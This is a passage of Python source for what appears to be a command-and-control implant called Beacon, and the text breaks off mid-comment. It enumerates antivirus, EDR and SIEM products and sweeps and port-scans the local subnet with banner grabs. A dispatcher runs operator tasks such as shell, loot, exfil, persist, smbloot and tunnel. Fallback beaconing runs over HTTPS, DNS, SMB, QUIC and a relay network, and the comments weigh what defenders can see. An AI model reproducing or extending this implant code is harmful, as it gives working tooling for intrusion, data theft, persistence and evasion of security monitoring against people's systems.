        ("CortexXDR", "Cortex XDR", "edr"),
        ("elastic-agent", "Elastic Agent", "edr"),
        ("elastic-endpoint", "Elastic Endpoint", "edr"),
        ("xagt", "Trellix/FireEye HX", "edr"),
        ("CylanceSvc", "Cylance", "edr"),
        ("TaniumClient", "Tanium", "edr"),
        ("QualysAgent", "Qualys Agent", "edr"),
        ("ir_agent", "Rapid7 InsightAgent", "edr"),
        ("AVP", "Kaspersky", "av"),
        ("klnagent", "Kaspersky Network Agent", "av"),
        ("EPSecurityService", "Bitdefender", "av"),
        ("BDAuxSrv", "Bitdefender Aux", "av"),
        ("SAVService", "Sophos AV", "edr"),
        ("SophosAgent", "Sophos Agent", "edr"),
        ("hmpalert", "Sophos Intercept X", "edr"),
        ("McShield", "McAfee/Trellix", "av"),
        ("masvc", "McAfee Agent", "av"),
        ("mfemms", "McAfee Management", "av"),
        ("ekrn", "ESET", "av"),
        ("AvastSvc", "Avast", "av"),
        ("avgnt", "AVG", "av"),
        ("fshoster", "WithSecure/F-Secure", "av"),
        ("ccSvcHst", "Symantec SEP", "av"),
        ("SepMasterService", "Symantec Master", "av"),
        ("SplunkForwarder", "Splunk Forwarder", "siem"),
        ("splunkd", "Splunk Daemon", "siem"),
        ("wazuh-agent", "Wazuh Agent", "siem"),
        ("OssecSvc", "OSSEC", "siem"),
        ("Sysmon", "Sysmon", "audit"),
        ("Sysmon64", "Sysmon x64", "audit"),
        ("osqueryd", "osquery", "audit"),
    ]

    _AV_PROCS_LINUX = [
        ("clamd", "ClamAV", "av"),
        ("freshclam", "ClamAV Updater", "av"),
        ("falcon-sensor", "CrowdStrike Falcon", "edr"),
        ("cbagentd", "Carbon Black", "edr"),
        ("SentinelAgent", "SentinelOne", "edr"),
        ("elastic-agent", "Elastic Agent", "edr"),
        ("elastic-endpoint", "Elastic Endpoint", "edr"),
        ("xagt", "Trellix/FireEye HX", "edr"),
        ("cortex-xdr", "Cortex XDR", "edr"),
        ("splunkd", "Splunk", "siem"),
        ("wazuh-agentd", "Wazuh", "siem"),
        ("ossec-agentd", "OSSEC", "siem"),
        ("ossec-syscheckd", "OSSEC Syscheck", "siem"),
        ("auditd", "Linux Audit", "audit"),
        ("osqueryd", "osquery", "audit"),
        ("snort", "Snort IDS", "ids"),
        ("suricata", "Suricata IDS", "ids"),
        ("velociraptor", "Velociraptor DFIR", "dfir"),
        ("grr_agent", "GRR Agent", "dfir"),
        ("savd", "Sophos AV", "edr"),
        ("SophosAgent", "Sophos Agent", "edr"),
    ]

    def _exec_avenum(self) -> str:
        """Enumerate AV/EDR/SIEM/audit tools on the system."""
        findings = []
        system = platform.system()

        if system == "Windows":
            # Check services via sc query
            for svc_name, display, cat in self._AV_SERVICES_WIN:
                try:
                    r = subprocess.run(
                        ["sc", "query", svc_name],
                        capture_output=True, text=True, timeout=5,
                    )
                    if r.returncode == 0 and "RUNNING" in r.stdout:
                        findings.append((display, cat, "running"))
                    elif r.returncode == 0 and "STOPPED" in r.stdout:
                        findings.append((display, cat, "stopped"))
                except Exception:
                    pass

            # WMI AntiVirusProduct (SecurityCenter2)
            try:
                r = subprocess.run(
                    ["powershell", "-NoProfile", "-Command",
                     "Get-CimInstance -Namespace root/SecurityCenter2 "
                     "-ClassName AntiVirusProduct | "
                     "Select-Object displayName,productState | "
                     "Format-List"],
                    capture_output=True, text=True, timeout=15,
                )
                if r.returncode == 0 and r.stdout.strip():
                    for block in r.stdout.split("\n\n"):
                        name = ""
                        state = ""
                        for line in block.splitlines():
                            if "displayName" in line:
                                name = line.split(":", 1)[-1].strip()
                            if "productState" in line:
                                state = line.split(":", 1)[-1].strip()
                        if name:
                            try:
                                ps = int(state)
                                enabled = bool((ps >> 12) & 1)
                                updated = not bool((ps >> 4) & 1)
                            except (ValueError, TypeError):
                                enabled, updated = None, None
                            status_parts = []
                            if enabled is True:
                                status_parts.append("enabled")
                            elif enabled is False:
                                status_parts.append("disabled")
                            if updated is True:
                                status_parts.append("up-to-date")
                            elif updated is False:
                                status_parts.append("outdated")
                            status_str = ", ".join(status_parts) if status_parts else "registered"
                            already = any(name.lower() in f[0].lower() for f in findings)
                            if not already:
                                findings.append((name, "av/wmi", status_str))
            except Exception:
                pass

            # Check Windows Firewall
            try:
                r = subprocess.run(
                    ["netsh", "advfirewall", "show", "allprofiles", "state"],
                    capture_output=True, text=True, timeout=10,
                )
                if r.returncode == 0:
                    on_count = r.stdout.lower().count("on")
                    off_count = r.stdout.lower().count("off")
                    findings.append(("Windows Firewall", "fw",
                                     f"{on_count} on / {off_count} off"))
            except Exception:
                pass

            # Check AMSI via registry
            try:
                r = subprocess.run(
                    ["reg", "query",
                     r"HKLM\SOFTWARE\Microsoft\AMSI\Providers"],
                    capture_output=True, text=True, timeout=5,
                )
                provider_count = sum(1 for l in r.stdout.splitlines()
                                     if l.strip().startswith("HKEY"))
                findings.append(("AMSI", "audit",
                                 f"{provider_count} providers"))
            except Exception:
                pass

            # Check AppLocker
            try:
                r = subprocess.run(
                    ["powershell", "-NoProfile", "-Command",
                     "(Get-AppLockerPolicy -Effective).RuleCollections.Count"],
                    capture_output=True, text=True, timeout=10,
                )
                if r.returncode == 0 and r.stdout.strip():
                    cnt = r.stdout.strip()
                    findings.append(("AppLocker", "policy",
                                     f"{cnt} rule collections"))
            except Exception:
                pass

        else:
            # Linux: check running processes
            try:
                r = subprocess.run(
                    ["ps", "axo", "comm"], capture_output=True,
                    text=True, timeout=10,
                )
                procs = set(r.stdout.strip().splitlines())
                for proc_name, display, cat in self._AV_PROCS_LINUX:
                    if proc_name in procs:
                        findings.append((display, cat, "running"))
            except Exception:
                pass

            # Check iptables rules count
            try:
                r = subprocess.run(
                    ["iptables", "-L", "-n", "--line-numbers"],
                    capture_output=True, text=True, timeout=10,
                )
                if r.returncode == 0:
                    rules = sum(1 for l in r.stdout.splitlines()
                                if l and not l.startswith("Chain")
                                and not l.startswith("num"))
                    findings.append(("iptables", "fw", f"{rules} rules"))
            except Exception:
                pass

            # Check SELinux
            try:
                r = subprocess.run(
                    ["getenforce"], capture_output=True, text=True, timeout=5,
                )
                if r.returncode == 0:
                    findings.append(("SELinux", "policy",
                                     r.stdout.strip().lower()))
            except Exception:
                pass

            # Check AppArmor
            try:
                aa = Path("/sys/kernel/security/apparmor/profiles")
                if aa.exists():
                    count = sum(1 for _ in aa.read_text().splitlines())
                    findings.append(("AppArmor", "policy",
                                     f"{count} profiles"))
            except Exception:
                pass

        if not findings:
            return "No AV/EDR/SIEM tools detected (limited enumeration)"

        lines = [f"{'Tool':<35} {'Category':<10} {'Status':<20}",
                 "-" * 65]
        for name, cat, status in findings:
            lines.append(f"{name:<35} {cat:<10} {status:<20}")
        lines.append(f"\n{len(findings)} security tool(s) detected on "
                      f"{platform.node()} ({system})")
        return "\n".join(lines)

    # ── ARP table ──

    _MAC_PREFIXES = {
        "00:50:56": "VMware", "00:0c:29": "VMware", "00:05:69": "VMware",
        "00:1c:14": "VMware", "00:15:5d": "Hyper-V", "08:00:27": "VirtualBox",
        "0a:00:27": "VirtualBox", "52:54:00": "QEMU/KVM",
        "b8:27:eb": "Raspberry Pi", "dc:a6:32": "Raspberry Pi",
        "e4:5f:01": "Raspberry Pi", "d8:3a:dd": "Raspberry Pi",
        "ac:de:48": "Apple", "00:1b:63": "Apple", "3c:22:fb": "Apple",
        "f8:ff:c2": "Apple",
        "00:1a:a0": "Dell", "f8:db:88": "Dell", "00:14:22": "Dell",
        "00:1e:c9": "Dell",
        "00:25:b5": "HP", "3c:d9:2b": "HP", "d4:c9:ef": "HP",
        "70:10:6f": "HP",
        "00:1c:c0": "Intel", "a4:bf:01": "Intel", "00:1b:21": "Intel",
        "f8:63:3f": "Intel",
        "00:04:4b": "Nvidia", "48:b0:2d": "Nvidia",
        "b4:2e:99": "Cisco", "00:1b:0d": "Cisco", "00:1e:14": "Cisco",
        "00:26:0b": "Cisco", "00:50:0f": "Cisco",
        "00:09:0f": "Fortinet", "00:60:b0": "Hewlett Packard",
        "f0:9f:c2": "Ubiquiti", "24:a4:3c": "Ubiquiti",
        "44:d9:e7": "Ubiquiti", "fc:ec:da": "Ubiquiti",
        "00:1a:2b": "Juniper", "00:05:85": "Juniper",
        "00:23:9c": "Juniper",
        "00:0d:b9": "PC Engines", "00:08:e3": "Huawei",
        "00:e0:fc": "Huawei", "48:46:fb": "Huawei",
        "08:00:20": "Sun/Oracle", "00:03:ba": "Sun/Oracle",
        "00:1d:09": "TP-Link", "50:c7:bf": "TP-Link",
        "ec:08:6b": "TP-Link",
        "a8:5e:45": "ASUS", "00:1a:92": "ASUS",
        "00:1f:1f": "ASUS",
        "bc:5f:f4": "ASRock", "d0:50:99": "ASRock",
        "00:0e:8f": "Netgear", "c0:ff:d4": "Netgear",
        "30:46:9a": "Netgear",
        "e0:91:f5": "Synology", "00:11:32": "Synology",
        "c4:3d:c7": "Netgear", "20:cf:30": "QNAP",
        "00:08:9b": "QNAP",
        "b0:be:76": "TP-Link", "14:cc:20": "TP-Link",
        "00:24:d4": "Freebox", "68:a3:78": "Freebox",
        "02:42": "Docker",
    }

    @classmethod
    def _mac_vendor(cls, mac: str) -> str:
        m = mac.lower().replace("-", ":")
        for prefix_len in (8, 5):
            prefix = m[:prefix_len]
            if prefix in cls._MAC_PREFIXES:
                return cls._MAC_PREFIXES[prefix]
        return ""

    @staticmethod
    def _guess_os(ports: list, vendor: str) -> str:
        ps = set(ports)
        if 3389 in ps or 135 in ps or 139 in ps:
            return "Windows"
        if 548 in ps or 5353 in ps:
            return "macOS" if "Apple" in vendor else "Apple/macOS"
        if 22 in ps and 111 in ps:
            return "Linux/Unix"
        if 22 in ps:
            return "Linux"
        if 80 in ps or 443 in ps:
            if vendor:
                if "Cisco" in vendor or "Juniper" in vendor or "Fortinet" in vendor:
                    return "Network Device"
                if "Ubiquiti" in vendor:
                    return "Ubiquiti AP"
                if "Synology" in vendor or "QNAP" in vendor:
                    return "NAS"
            return "Web Device"
        if vendor and ("Raspberry" in vendor):
            return "Linux (RPi)"
        return ""

    @staticmethod
    def _probe_ports(ip: str, ports: list, timeout: float = 0.8) -> list:
        open_ports = []
        for p in ports:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(timeout)
                s.connect((ip, p))
                open_ports.append(p)
                s.close()
            except Exception:
                pass
        return open_ports

    _SSL_PORTS = {443, 993, 995, 8443, 636, 989, 990, 992, 5986, 9443}

    @staticmethod
    def _grab_banner(ip: str, port: int, timeout: float = 1.5) -> str:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(timeout)
            s.connect((ip, port))
            if port in Beacon._SSL_PORTS or port == 443:
                s.close()
                return Beacon._probe_ssl(ip, port, timeout)
            if port in (80, 8080, 8888, 9090):
                s.sendall(b"HEAD / HTTP/1.1\r\nHost: " + ip.encode() + b"\r\nConnection: close\r\n\r\n")
            elif port == 21:
                pass
            elif port == 25:
                pass
            else:
                s.sendall(b"\r\n")
            s.settimeout(2.0)
            data = s.recv(512)
            s.close()
            line = data.decode("utf-8", errors="replace").split("\n")[0].strip()
            return line[:160]
        except Exception:
            return ""

    @staticmethod
    def _probe_ssl(ip: str, port: int, timeout: float = 2.0) -> str:
        try:
            ctx = ssl.create_default_context()
            # Unverified on purpose, and not covered by
            # `c2.fallback.https.verify_ssl`: this exists to *report* a
            # target's certificate -- issuer, subject, expiry,
            # fingerprint -- and a scan that verified would refuse exactly
            # the self-signed and expired hosts it is run to find.
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            with socket.create_connection((ip, port), timeout=timeout) as sock:
                with ctx.wrap_socket(sock, server_hostname=ip) as ssock:
                    cert = ssock.getpeercert(binary_form=False)
                    der = ssock.getpeercert(binary_form=True)
                    ver = ssock.version() or "?"
                    if cert:
                        subj = dict(x[0] for x in cert.get("subject", ()))
                        cn = subj.get("commonName", "?")
                        issuer = dict(x[0] for x in cert.get("issuer", ()))
                        issuer_cn = issuer.get("commonName", issuer.get("organizationName", "?"))
                        not_after = cert.get("notAfter", "?")
                        san_list = []
                        for typ, val in cert.get("subjectAltName", ()):
                            if typ == "DNS":
                                san_list.append(val)
                        san = ", ".join(san_list[:4])
                        parts = [ver, f"CN={cn}"]
                        if issuer_cn != cn:
                            parts.append(f"Issuer={issuer_cn}")
                        parts.append(f"Expires={not_after}")
                        if san:
                            parts.append(f"SAN=[{san}]")
                        return " | ".join(parts)
                    else:
                        return f"{ver} | self-signed/no-cert"
        except ssl.SSLError as e:
            return f"SSL-Error: {str(e)[:80]}"
        except Exception:
            return "SSL"

    _PORT_NAMES = {
        21: "FTP", 22: "SSH", 23: "Telnet", 25: "SMTP", 53: "DNS",
        80: "HTTP", 110: "POP3", 111: "RPC", 135: "MSRPC", 139: "NetBIOS",
        143: "IMAP", 161: "SNMP", 389: "LDAP", 443: "HTTPS", 445: "SMB",
        548: "AFP", 631: "IPP", 993: "IMAPS", 995: "POP3S",
        1433: "MSSQL", 1521: "Oracle", 3306: "MySQL", 3389: "RDP",
        5353: "mDNS", 5432: "PostgreSQL", 5900: "VNC", 5985: "WinRM",
        6379: "Redis", 8080: "HTTP-Alt", 8443: "HTTPS-Alt",
        8888: "HTTP-Alt", 9090: "HTTP-Alt", 9200: "Elasticsearch",
        27017: "MongoDB",
    }

    def _ping_sweep(self):
        local_ips = self._get_local_ips()
        if not local_ips:
            return
        bases = set()
        for ip in local_ips:
            parts = ip.rsplit(".", 1)
            if len(parts) == 2:
                bases.add(parts[0])

        def _ping(target):
            try:
                if platform.system() == "Windows":
                    subprocess.run(
                        ["ping", "-n", "1", "-w", "500", target],
                        capture_output=True, timeout=3,
                    )
                else:
                    subprocess.run(
                        ["ping", "-c", "1", "-W", "1", target],
                        capture_output=True, timeout=3,
                    )
            except Exception:
                pass

        threads = []
        for base in list(bases)[:3]:
            for i in range(1, 255):
                t = threading.Thread(target=_ping, args=(f"{base}.{i}",), daemon=True)
                threads.append(t)
                t.start()
                if len(threads) >= 30:
                    for tt in threads:
                        tt.join(timeout=2)
                    threads = []
        for tt in threads:
            tt.join(timeout=2)

    def _exec_arptable(self) -> str:
        self._ping_sweep()
        entries = []
        try:
            if platform.system() == "Windows":
                r = subprocess.run(
                    ["arp", "-a"], capture_output=True, text=True, timeout=10,
                )
                for line in r.stdout.splitlines():
                    parts = line.split()
                    if len(parts) >= 3 and parts[0].count(".") == 3:
                        ip = parts[0]
                        mac = parts[1].replace("-", ":")
                        typ = parts[2] if len(parts) > 2 else "?"
                        first_octet = int(ip.split(".")[0])
                        if ip not in ("255.255.255.255",) and not ip.endswith(".255") and first_octet < 224:
                            entries.append({"ip": ip, "mac": mac, "type": typ})
            else:
                r = subprocess.run(
                    ["arp", "-a"], capture_output=True, text=True, timeout=10,
                )
                if r.returncode != 0:
                    r = subprocess.run(
                        ["ip", "neigh", "show"], capture_output=True, text=True, timeout=10,
                    )
                for line in r.stdout.splitlines():
                    ip_m = re.search(r"(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})", line)
                    mac_m = re.search(r"([\da-fA-F]{2}[:-]){5}[\da-fA-F]{2}", line)
                    if ip_m:
                        ip = ip_m.group(1)
                        mac = mac_m.group(0) if mac_m else "?"
                        first_octet = int(ip.split(".")[0])
                        if ip not in ("255.255.255.255",) and not ip.endswith(".255") and first_octet < 224:
                            entries.append({"ip": ip, "mac": mac, "type": "?"})
        except Exception as e:
            return f"[error] {e}"

        seen_ips = set()
        unique = []
        for ent in entries:
            if ent["ip"] not in seen_ips:
                seen_ips.add(ent["ip"])
                unique.append(ent)
        entries = unique

        my_ips = set(self._get_local_ips())
        common_ports = [21,22,23,25,53,80,110,111,135,139,143,161,389,
                        443,445,548,636,631,993,995,1433,1521,
                        3306,3389,5353,5432,5900,5985,5986,
                        6379,8080,8443,8888,9090,9200,9443,27017]
        threads = []
        lock = threading.Lock()

        def enrich(ent):
            ip = ent["ip"]
            try:
                h = socket.getfqdn(ip)
                ent["hostname"] = "" if h == ip else h
            except Exception:
                ent["hostname"] = ""
            ent["vendor"] = self._mac_vendor(ent["mac"])
            ent["ports"] = self._probe_ports(ip, common_ports)
            ent["os_guess"] = self._guess_os(ent["ports"], ent["vendor"])
            ent["self"] = ip in my_ips
            banners = {}
            for p in ent["ports"][:8]:
                b = self._grab_banner(ip, p)
                if b:
                    banners[str(p)] = b
            ent["banners"] = banners
            port_info = []
            for p in ent["ports"]:
                name = self._PORT_NAMES.get(p, "")
                banner = banners.get(p, "")
                s = str(p)
                if name:
                    s += "/" + name
                if banner:
                    s += " (" + banner + ")"
                port_info.append(s)
            ent["port_info"] = port_info

        for ent in entries:
            t = threading.Thread(target=enrich, args=(ent,), daemon=True)
            threads.append(t)
            t.start()
            if len(threads) >= 10:
                for tt in threads:
                    tt.join(timeout=5)
                threads = []
        for tt in threads:
            tt.join(timeout=5)

        result = json.dumps({"entries": entries, "count": len(entries)})
        return result

    # ── Network scan ──

    def _exec_netscan(self, args: str) -> str:
        timeout_s = 1
        parts = args.strip().split() if args else []
        subnet = parts[0] if parts else ""

        if not subnet:
            for ip in self._get_local_ips():
                octets = ip.rsplit(".", 1)
                if len(octets) == 2:
                    subnet = octets[0] + ".0/24"
                    break

        if not subnet:
            return "[error] No subnet specified and no local IP found"

        base = subnet.split("/")[0].rsplit(".", 1)[0]
        results = []
        results.append(f"Scanning {base}.0/24 ...")

        def _ping_host(ip):
            try:
                if platform.system() == "Windows":
                    r = subprocess.run(
                        ["ping", "-n", "1", "-w", str(timeout_s * 1000), ip],
                        capture_output=True, text=True, timeout=timeout_s + 2,
                    )
                else:
                    r = subprocess.run(
                        ["ping", "-c", "1", "-W", str(timeout_s), ip],
                        capture_output=True, text=True, timeout=timeout_s + 2,
                    )
                return r.returncode == 0
            except Exception:
                return False

        def _tcp_probe(ip, port):
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(timeout_s)
                s.connect((ip, port))
                s.close()
                return True
            except Exception:
                return False

        alive = []
        threads = []
        lock = threading.Lock()

        def scan_host(ip):
            if _ping_host(ip) or _tcp_probe(ip, 445) or _tcp_probe(ip, 22):
                hostname = ""
                try:
                    hostname = socket.getfqdn(ip)
                    if hostname == ip:
                        hostname = ""
                except Exception:
                    pass
                ports = []
                for p in [22, 80, 135, 139, 443, 445, 3389, 8080, 8443]:
                    if _tcp_probe(ip, p):
                        ports.append(p)
                with lock:
                    alive.append({"ip": ip, "hostname": hostname, "ports": ports})

        for i in range(1, 255):
            ip = f"{base}.{i}"
            t = threading.Thread(target=scan_host, args=(ip,), daemon=True)
            threads.append(t)
            t.start()
            if len(threads) >= 20:
                for t in threads:
                    t.join(timeout=timeout_s + 3)
                threads = []

        for t in threads:
            t.join(timeout=timeout_s + 3)

        alive.sort(key=lambda h: tuple(int(o) for o in h["ip"].split(".")))
        my_ips = set(self._get_local_ips())

        for h in alive:
            marker = " [SELF]" if h["ip"] in my_ips else ""
            port_str = ",".join(str(p) for p in h["ports"]) if h["ports"] else "-"
            host_str = f' ({h["hostname"]})' if h["hostname"] else ""
            results.append(f'  {h["ip"]}{host_str}  ports:[{port_str}]{marker}')

        results.append(f"\n{len(alive)} hosts alive")
        return "\n".join(results)

    # ── Task dispatcher ──

    def _process_tasking_batch(self, tasking: dict):
        """Run a {"tasks": [...]} batch in order, or a lone task dict from an
        older server once."""
        if not tasking:
            return
        if "tasks" not in tasking:
            self._process_tasking(tasking)
            return
        tasks = tasking["tasks"]
        if not isinstance(tasks, list):
            logger.warning("Ignoring malformed task batch: %s", type(tasks).__name__)
            return
        for task in tasks:
            if not isinstance(task, dict):
                continue
            try:
                self._process_tasking(task)
            except Exception as e:
                logger.warning("Task %s failed: %s", task.get("id", "?"), e)
            # kill clears _running; the rest of the batch must not follow it.
            if not self._running:
                break

    def _process_tasking(self, tasking: dict):
        if not tasking:
            return

        cmd = tasking.get("cmd", "")
        args = tasking.get("args", "")
        task_id = tasking.get("id", "")
        data = tasking.get("data", "")

        status = "ok"
        output = ""
        result_data = None

        try:
            if cmd == "reconfig":
                try:
                    reconf = json.loads(data) if isinstance(data, str) else data
                    parts = []
                    if "c2_profile" in reconf:
                        self._c2_profile = reconf["c2_profile"]
                        parts.append("C2 profile updated")
                        if self._c2_profile.get("useragent"):
                            parts.append(f"UA: {self._c2_profile['useragent'][:60]}")
                        n_get = len(self._c2_profile.get("http_get", {}).get("uris", []))
                        n_post = len(self._c2_profile.get("http_post", {}).get("uris", []))
                        if n_get or n_post:
                            parts.append(f"URIs: {n_get} GET, {n_post} POST")
                        logger.info("C2 profile reconfigured dynamically")
                    if reconf.get("sleeptime"):
                        asked = int(reconf["sleeptime"]) / 1000
                        self.interval = _clamp_interval(asked)
                        parts.append("interval=%gs%s"
                                     % (self.interval,
                                        _interval_note(asked, self.interval)))
                    if reconf.get("jitter"):
                        self.jitter = max(0, min(100, int(reconf["jitter"]))) / 100.0
                        parts.append(f"jitter={int(self.jitter*100)}%")
                    output = " — ".join(parts) if parts else "No changes applied"
                except Exception as e:
                    status = "error"
                    output = f"Reconfig failed: {e}"

            elif cmd == "sleep":
                parts = str(args).split()
                asked = float(parts[0])
                self.interval = _clamp_interval(asked)
                if len(parts) > 1:
                    self.jitter = max(0, min(100, float(parts[1]))) / 100.0
                output = f"Sleep {self.interval}s jitter {int(self.jitter * 100)}%"
                # Said rather than clamped in silence, and the clause
                # names the bound that actually cut it: see
                # `_interval_note`.
                output += _interval_note(asked, self.interval)
                logger.info(output)

            elif cmd == "kill":
                logger.warning("Kill command received")
                output = "Shutting down"
                self._running = False

            elif cmd == "shell":
                timeout = tasking.get("timeout", 300)
                output = self._exec_shell(args, timeout=timeout)

            elif cmd == "ls":
                output = self._exec_ls(args or ".")
            elif cmd == "lsjson":
                output = self._exec_lsjson(args or ".")

            elif cmd == "cat":
                output = self._exec_cat(args)

            elif cmd == "pwd":
                output = self._exec_pwd()

            elif cmd == "cd":
                output = self._exec_cd(args)

            elif cmd == "cp":
                parts = args.split(None, 1)
                if len(parts) == 2:
                    output = self._exec_cp(parts[0], parts[1])
                else:
                    status, output = "error", "Usage: cp <src> <dst>"

            elif cmd == "mv":
                parts = args.split(None, 1)
                if len(parts) == 2:
                    output = self._exec_mv(parts[0], parts[1])
                else:
                    status, output = "error", "Usage: mv <src> <dst>"

            elif cmd == "rm":
                output = self._exec_rm(args)

            elif cmd == "mkdir":
                output = self._exec_mkdir(args)

            elif cmd == "chmod":
                parts = args.split(None, 1)
                if len(parts) == 2:
                    output = self._exec_chmod(parts[0], parts[1])
                else:
                    status, output = "error", "Usage: chmod <mode> <path>"

            elif cmd == "write":
                output = self._exec_write(args, data)

            elif cmd == "upload":
                output = self._exec_upload(args, data)

            elif cmd == "download":
                dl = self._exec_download(args)
                if "error" in dl:
                    status = "error"
                    output = dl["error"]
                else:
                    output = f"Downloaded {dl['filename']} ({dl['size']} bytes)"
                    result_data = dl

            elif cmd == "loot":
                dl = self._exec_loot(args)
                if "error" in dl:
                    status = "error"
                    output = dl["error"]
                else:
                    fc = dl.get("files", 1)
                    output = f"Looted {dl['filename']} ({dl['size']} bytes, {fc} files)"
                    result_data = dl

            elif cmd == "exfil":
                output = "Exfil scan triggered"
                logger.info("Exfil tasking received")

            elif cmd == "netscan":
                output = self._exec_netscan(args)

            elif cmd == "arptable":
                output = self._exec_arptable()

            elif cmd == "persist":
                output = self._exec_persist(args)

            elif cmd == "unpersist":
                output = self._exec_unpersist(args)

            elif cmd == "proxyinfo":
                output = self._exec_proxyinfo()

            elif cmd == "egress":
                # Beside `proxyinfo`, which is the verb that reports what
                # this one changes.
                output = self._exec_egress(args)

            elif cmd == "avenum":
                output = self._exec_avenum()

            elif cmd == "smbloot":
                output = self._exec_smbloot(args)

            elif cmd == "tunnel":
                output = self._exec_tunnel(args)

            else:
                status = "error"
                output = f"Unknown command: {cmd}"

        except Exception as e:
            status = "error"
            output = f"[exception: {e}]"

        if task_id:
            sent = False
            if self.https_enabled and not sent:
                try:
                    self._send_result_https(task_id, status, output, result_data)
                    sent = True
                except Exception:
                    pass
            if self.smb_enabled and not sent:
                try:
                    self._send_result_smb(task_id, status, output, result_data)
                    sent = True
                except Exception:
                    pass
            if self.quic_enabled and not sent:
                try:
                    self._send_result_quic(task_id, status, output, result_data)
                    sent = True
                except Exception:
                    pass
            if self.gsocket_enabled and not sent:
                # Last, as the leg is last in the tasking chain, and for
                # the same reason: it is the one that costs a child
                # process. A result that reaches the server through the
                # carrier is also the only way work tasked over the
                # rescue gets reported at all, since DNS carries nothing
                # out.
                try:
                    self._send_result_gsocket(task_id, status, output,
                                              result_data)
                    sent = True
                except Exception:
                    pass

    # ── Main loop ──

    def _beacon_loop(self):
        logger.info(
            "Beacon started — ID=%s interval=%ds jitter=%d%%",
            self._implant_id, self.interval, int(self.jitter * 100),
        )

        # The preamble, and not an HTTPS one: it used to be gated on
        # `https_enabled`, which was true enough while HTTPS was the only
        # leg that carried a registration of its own. The configuration
        # this beacon's fifth leg exists for is the one where HTTPS is
        # off, and gated on it such an implant never registered at all --
        # it never appeared in the fleet, and looked healthy from every
        # other angle.
        #
        # Gated on there being something to try rather than attempted
        # regardless: a walk of an empty chain would spend all ten
        # attempts and ten backoff sleeps before the first cycle, and
        # then warn about a registration nothing could have attempted. A
        # gsocket-only implant is exactly that case at beacon start --
        # its carrier is not up, because the latch and nothing else
        # starts it -- so it skips this and registers from inside the
        # loop instead, on the cycle after the latch brought the carrier
        # up. See `_registration_legs`.
        #
        # One attempt is one walk of the chain, so for an HTTPS-only
        # beacon the ten attempts, the backoff and the warning are
        # exactly what they always were.
        if self._registration_legs():
            attempts = 0
            while self._running and not self._registered and attempts < 10:
                if self._register_upstream():
                    self._consecutive_failures = 0
                    break
                attempts += 1
                self._consecutive_failures = attempts
                self._backoff_sleep()
            if not self._registered:
                logger.warning("Registration failed, proceeding unregistered")
                self._consecutive_failures = 0

        while self._running:
            tasking = None
            # Which leg delivered, if any. It decides whether the rescue
            # latch re-arms, and only an *upstream* leg may do that:
            # receiving over DNS proves nothing about getting out, because
            # that channel is receive-only. Letting DNS re-arm it made the
            # rescue periodic -- the agent answers a rescue with one
            # attempt, the attempt arrives over DNS, the latch opens, the
            # attempt fails, and the next cycle sends another. Measured at
            # six queries in twelve cycles before this was fixed.
            delivered_by = None
            # Whatever the last cycle learned is no longer true. A failure
            # from three cycles ago riding along in a rescue would make an
            # operator read a stale reason as a current one.
            self._start_cycle()

            if self.https_enabled:
                tasking = self._beacon_https()
                if tasking is not None:
                    delivered_by = "https"

            if tasking is None and self.dns_enabled:
                tasking = self._beacon_dns()
                if tasking is not None:
                    delivered_by = "dns"

            if tasking is None and self.smb_enabled:
                tasking = self._beacon_smb()
                if tasking is not None:
                    delivered_by = "smb"
                # Not `_registered = True`: the id the server assigned has
                # to be adopted too, or every result afterwards is filed
                # under the implant id and misses the agent's `history`.
                # See `_adopt_registration`, which all four upstream legs
                # share.
                self._adopt_registration(tasking)

            if tasking is None and self.quic_enabled:
                tasking = self._beacon_quic()
                if tasking is not None:
                    delivered_by = "quic"
                self._adopt_registration(tasking)

            if tasking is None and self.gsocket_enabled:
                # Last, and it does not start the carrier: that happens
                # below, once this cycle has concluded that nothing
                # delivered. So the first cycle of an outage finds no
                # carrier and records `carrier_failed`, which is the price
                # of a healthy implant holding no connection to the relay
                # network -- see `_beacon_gsocket`.
                tasking = self._beacon_gsocket()
                if tasking is not None:
                    delivered_by = "gsocket"
                self._adopt_registration(tasking)

            # Stuck means no *upstream* leg delivered -- not that nothing
            # came back. The team server's DNS tasking route answers with
            # an encrypted body even when the queue is empty, on purpose,
            # so that it is not an existence oracle; that body decrypts to
            # {} and `tasking` is therefore rarely None. Keying the trigger
            # on `tasking is None` meant a beacon with three dead upstream
            # legs and a reachable DNS listener looked fine to itself for
            # ever, and the rescue never fired in the one configuration it
            # exists for. Receiving work over DNS is not getting out: the
            # results of that work cannot be reported either.
            if delivered_by not in _RESCUE_UPSTREAM:
                # Another cycle with no way out. Counted before anything
                # acts on it, because this is where "the first stuck
                # cycle" is defined and the decider may not act on it.
                self._stuck_cycles += 1
                # The way out's two ends, in this order and here.
                #
                # Absorbing first, and **before `_maybe_rescue`**: the
                # scout's `dot1x_seen` and `portal_answered` are bits of
                # the record the rescue is about to send, so a cycle that
                # absorbed afterwards would report a port as unwatched
                # that the tap had just seen authenticate. They are also
                # the names a rule may match, and `_egress_act` below
                # reads the same evidence.
                #
                # Publishing second, and **before `_egress_act`**: the
                # state file is what `_way_out_record_attempt` appends
                # this cycle's attempt to, so a window published after the
                # attempt would lose it. One write and one append per
                # stuck cycle.
                #
                # Both are no-ops with `c2.way_out` off, which is how this
                # ships, and neither can raise.
                self._way_out_absorb_flags()
                self._way_out_publish_state()
                # The gsocket leg's latch. It is the operator's decision
                # and not an optimisation: a healthy implant holds no
                # connection to the Global Socket Relay Network at all,
                # because that is a connection a defender can see and the
                # four legs above were working. Once started it is never
                # stopped, so the second outage costs no readiness wait.
                #
                # Before `_maybe_rescue` and not after: if the carrier
                # cannot be started, the reason is the most useful thing
                # the rescue can carry, and a start attempted afterwards
                # would report it one cycle late. It is also the whole
                # restart loop -- a cycle whose carrier died is a cycle
                # where nothing delivered, so this is where it comes back.
                #
                # **With the decider enabled the latch moves behind it**,
                # to the bottom of this branch, which is the operator's
                # decision too: an `egress gsocket` rule could otherwise
                # only ever spend budget on a carrier that was already up
                # by the time the rule was read. The enabled case pays for
                # that twice -- the paragraph above is lost, since a
                # carrier started after the rescue reports its problem one
                # cycle late, and the first stuck cycle starts no carrier
                # at all, since the decider may not act on it and neither
                # may its fallback. Both are a trade the operator makes in
